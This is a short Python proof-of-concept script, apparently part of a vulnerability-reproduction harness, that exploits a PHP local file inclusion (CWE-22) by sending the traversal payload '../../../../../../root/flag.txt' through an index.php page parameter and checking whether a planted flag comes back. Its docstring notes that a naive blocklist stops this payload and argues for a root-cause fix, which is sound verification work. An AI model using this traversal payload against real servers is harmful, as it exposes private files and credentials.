"""Variant (class: path traversal / local file include, CWE-22).

Same sink and entry point as the PoC (``include($page)`` in ``includes/route.php``), reached with
a *relative* ``../`` traversal from the web root instead of an absolute path. It proves the flag
is reachable by ordinary directory climbing, and it is the technique a naive ``str_replace('../',
'')`` blocklist aims at - that blocklist removes the sequence and blocks this payload, which is
why a correct fix must constrain the target set at the root cause rather than scrub characters.

Contract: as ``poc_target.py`` (argv[1] = edge URL; ARES_RUN_FLAG = fresh flag; verdict is the
last stdout line + exit code; the flag is never printed).
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# Relative climb from /var/www/html up to / and down into /root/flag.txt.
PAYLOAD = "../../../../../../root/flag.txt"

url = base + "/index.php?page=" + urllib.parse.quote(PAYLOAD, safe="")
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
